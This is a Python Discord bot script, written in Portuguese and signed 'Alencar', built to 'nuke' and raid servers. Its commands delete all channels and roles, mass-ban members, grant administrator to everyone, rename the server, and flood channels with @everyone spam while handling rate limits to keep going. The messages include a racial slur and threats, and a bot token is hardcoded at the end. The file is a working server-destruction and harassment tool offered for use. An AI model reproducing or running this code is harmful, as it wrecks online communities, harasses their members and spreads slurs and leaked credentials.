import discord
import asyncio
import datetime
import aiohttp
from discord.ext import commands

bot = commands.Bot(command_prefix="n!", self_bot=False, intents=discord.Intents.all())

NUKE_NAMES = [
    "[🤬] nuked by Alencar",
    "[💀] nuked by Alencar",
    "[👽] nuked by Alencar",
]

FINAL_IMAGE = "https://i.supaimg.com/8a98f5c3-92c7-4d3b-b8d7-26b52fc28184/d53c82b2-d898-4668-b5ab-73356a31796a.jpg"

FINAL_TEXT = """🤬**TEU SERVIDOR CAIU NEGUINHO**🤣
**ALENCAR PASSANDO POR AQUI CARALHO ☠️**
```
███╗░░██╗██╗░░░██╗██╗░░██╗███████╗██████╗░
████╗░██║██║░░░██║██║░██╔╝██╔════╝██╔══██╗
██╔██╗██║██║░░░██║█████═╝░█████╗░░██║░░██║
██║╚████║██║░░░██║██╔═██╗░██╔══╝░░██║░░██║
██║░╚███║╚██████╔╝██║░╚██╗███████╗██████╔╝
╚═╝░░╚══╝░╚═════╝░╚═╝░░╚═╝╚══════╝╚═════╝░
```"""

CHANNEL_LIMIT = 100

# flag global para parar o raid
raid_active = False


@bot.command(name="nuke")
@commands.has_permissions(administrator=True)
async def nuke(ctx):
    init_embed = discord.Embed(description="```Iniciando nuke, aguarde...```")
    init_embed.set_footer(text="by Alencar")

    try:
        await ctx.send(content="## Executando nuke", embed=init_embed)
    except Exception:
        pass

    guild = ctx.guild

    async def delete_channel(channel):
        try:
            await channel.delete(reason="nuke by Alencar")
        except Exception:
            pass

    await asyncio.gather(*[delete_channel(ch) for ch in guild.channels])

    created_channels = []
    i = 0

    async def create_channel(name):
        try:
            ch = await guild.create_text_channel(name=name)
            created_channels.append(ch)
        except Exception:
            pass

    create_tasks = []
    while len(create_tasks) < CHANNEL_LIMIT:
        name = NUKE_NAMES[i % len(NUKE_NAMES)]
        create_tasks.append(create_channel(name))
        i += 1

    await asyncio.gather(*create_tasks)

    final_embed = discord.Embed(
        description=FINAL_TEXT,
        color=0xFF0000,
    )
    final_embed.set_image(url=FINAL_IMAGE)

    async def spam_channel(channel):
        for _ in range(50):
            try:
                await channel.send(content="@everyone", embed=final_embed)
            except Exception:
                break

    await asyncio.gather(*[spam_channel(ch) for ch in created_channels])


@bot.command(name="bannall")
@commands.has_permissions(administrator=True)
async def bannall(ctx):
    guild = ctx.guild

    confirm = discord.Embed(
        description="```Banindo todos os membros, aguarde...```",
        color=0xFF0000
    )
    confirm.set_footer(text="by Alencar")
    try:
        await ctx.send(content="## Executando bannall", embed=confirm)
    except Exception:
        pass

    async def ban_member(member):
        try:
            if member.id != guild.owner_id and member.id != bot.user.id:
                await member.ban(reason="bannall by Alencar", delete_message_days=0)
        except Exception:
            pass

    await asyncio.gather(*[ban_member(m) for m in guild.members])


@bot.command(name="admall")
@commands.has_permissions(administrator=True)
async def admall(ctx):
    guild = ctx.guild

    admin_role = next(
        (r for r in guild.roles if r.permissions.administrator and r != guild.default_role),
        None
    )

    if not admin_role:
        await ctx.send("nenhum cargo com admin encontrado no servidor.")
        return

    confirm = discord.Embed(
        description=f"```Setando {admin_role.name} em todos os membros, aguarde...```",
        color=0xFF0000
    )
    confirm.set_footer(text="by Alencar")
    try:
        await ctx.send(content="## Executando admall", embed=confirm)
    except Exception:
        pass

    async def give_admin(member):
        try:
            if not member.bot:
                await member.add_roles(admin_role, reason="admall by Alencar")
        except Exception:
            pass

    await asyncio.gather(*[give_admin(m) for m in guild.members])


@bot.command(name="rolecreate")
@commands.has_permissions(administrator=True)
async def rolecreate(ctx):
    guild = ctx.guild

    confirm = discord.Embed(
        description="```Deletando cargos e criando RAKED-BY-ALENCAR, aguarde...```",
        color=0xFF0000
    )
    confirm.set_footer(text="by Alencar")
    try:
        await ctx.send(content="## Executando rolecreate", embed=confirm)
    except Exception:
        pass

    async def delete_role(role):
        try:
            if role != guild.default_role and role < guild.me.top_role:
                await role.delete(reason="rolecreate by Alencar")
        except Exception:
            pass

    await asyncio.gather(*[delete_role(r) for r in guild.roles])

    created_roles = []

    async def create_role(_):
        try:
            role = await guild.create_role(
                name="RAKED-BY-ALENCAR",
                permissions=discord.Permissions(administrator=True),
                color=discord.Color.red(),
                reason="rolecreate by Alencar"
            )
            created_roles.append(role)
        except Exception:
            pass

    await asyncio.gather(*[create_role(i) for i in range(50)])

    async def give_roles(member):
        try:
            await member.add_roles(*created_roles, reason="rolecreate by Alencar")
        except Exception:
            pass

    await asyncio.gather(*[give_roles(m) for m in guild.members])


@bot.command(name="delnuke")
@commands.has_permissions(administrator=True)
async def delnuke(ctx):
    guild = ctx.guild

    confirm = discord.Embed(
        description="```Iniciando delnuke total, aguarde...```",
        color=0xFF0000
    )
    confirm.set_footer(text="by Alencar")
    try:
        await ctx.send(content="## Executando delnuke", embed=confirm)
    except Exception:
        pass

    async def edit_guild():
        try:
            async with aiohttp.ClientSession() as session:
                async with session.get("https://i.supaimg.com/8a98f5c3-92c7-4d3b-b8d7-26b52fc28184/f213f8be-8010-4fc0-a202-e7956ce0e74d.jpg") as resp:
                    icon_bytes = await resp.read()

            await guild.edit(
                name="RAKED BY ALENCAR",
                description="RAKED BY ALENCAR - ces rodaram negroids",
                icon=icon_bytes,
                reason="delnuke by Alencar"
            )
        except Exception:
            pass

    final_embed = discord.Embed(
        description=FINAL_TEXT,
        color=0xFF0000,
    )
    final_embed.set_image(url=FINAL_IMAGE)

    created_channels = []
    created_roles = []

    async def delete_channel(channel):
        try:
            await channel.delete(reason="delnuke by Alencar")
        except Exception:
            pass

    async def delete_role(role):
        try:
            if role != guild.default_role and role < guild.me.top_role:
                await role.delete(reason="delnuke by Alencar")
        except Exception:
            pass

    async def create_role(_):
        try:
            role = await guild.create_role(
                name="RAKED-BY-ALENCAR",
                permissions=discord.Permissions(administrator=True),
                color=discord.Color.red(),
                reason="delnuke by Alencar"
            )
            created_roles.append(role)
        except Exception:
            pass

    async def spam_channel(channel):
        for _ in range(100):
            try:
                await channel.send(content="@everyone", embed=final_embed)
            except Exception:
                break

    async def give_roles(member):
        try:
            if created_roles:
                await member.add_roles(*created_roles, reason="delnuke by Alencar")
        except Exception:
            pass

    async def pipeline_canais():
        async def criar_e_spammar(name):
            try:
                ch = await guild.create_text_channel(name=name)
                created_channels.append(ch)
                await spam_channel(ch)
            except Exception:
                pass

        channel_names = [NUKE_NAMES[i % len(NUKE_NAMES)] for i in range(100)]
        await asyncio.gather(*[criar_e_spammar(name) for name in channel_names])

    async def full_nuke():
        await asyncio.gather(
            edit_guild(),
            *[delete_channel(ch) for ch in list(guild.channels)],
            *[delete_role(r) for r in list(guild.roles)],
        )
        await asyncio.gather(
            pipeline_canais(),
            *[create_role(i) for i in range(50)],
            *[give_roles(m) for m in guild.members],
        )

    await full_nuke()


import random

_sem = asyncio.Semaphore(30)

RAID_MSGS = [
    "☠️💀 V O C Ê S   V Ã O   M O R R E R 💀☠️",
    "🩸🕷️ as paredes estão sangrando... 🕷️🩸",
    "👁️‍🗨️ EU TE VEJO. SEMPRE TE VI. 👁️‍🗨️",
    "🔪⚰️ RAID RAID RAID RAID RAID ⚰️🔪",
    "💀🕯️ a vela apagou. agora é só escuridão. 🕯️💀",
    "☠️🕸️ bem-vindo ao fim. 🕸️☠️",
]


async def _send_msg(channel_id: int, token: str):
    global raid_active
    async with _sem:
        if not raid_active:
            return
        url = f"https://discord.com/api/v10/channels/{channel_id}/messages"
        headers = {
            "Authorization": f"Bot {token}",
            "Content-Type": "application/json"
        }
        payload = {"content": random.choice(RAID_MSGS)}
        async with aiohttp.ClientSession() as session:
            while True:
                if not raid_active:
                    break
                async with session.post(url, headers=headers, json=payload) as resp:
                    if resp.status == 429:
                        data = await resp.json()
                        await asyncio.sleep(data.get("retry_after", 0.5))
                        continue
                    break


@bot.command(name="raid")
@commands.has_permissions(administrator=True)
async def raid_cmd(ctx, quantidade: int = 100):
    global raid_active
    raid_active = True
    channel_id = ctx.channel.id
    token = bot.http.token

    await ctx.send(f"☠️ **RAID INICIADO** — {quantidade} mensagens sendo disparadas... use `n!stopr` para parar.")

    tasks = [asyncio.create_task(_send_msg(channel_id, token)) for _ in range(quantidade)]
    await asyncio.gather(*tasks)


@bot.command(name="stopr")
@commands.has_permissions(administrator=True)
async def stopr(ctx):
    global raid_active
    raid_active = False
    await ctx.send("🛑 **Raid parado.**")


@bot.event
async def on_ready():
    try:
        synced = await bot.tree.sync()
        print(f"[OK] Logado como {bot.user} — {len(synced)} slash command(s) sincronizado(s)")
    except Exception as e:
        print(f"[ERRO] Falha ao sincronizar slash commands: {e}")


bot.run("MTU3NjQzMTAxMDA0MjYwOTcyNA.Gcrjx2.9Zn9ZbUM6fWvRMGQfyANkENpHdxliNJqUN84rc")
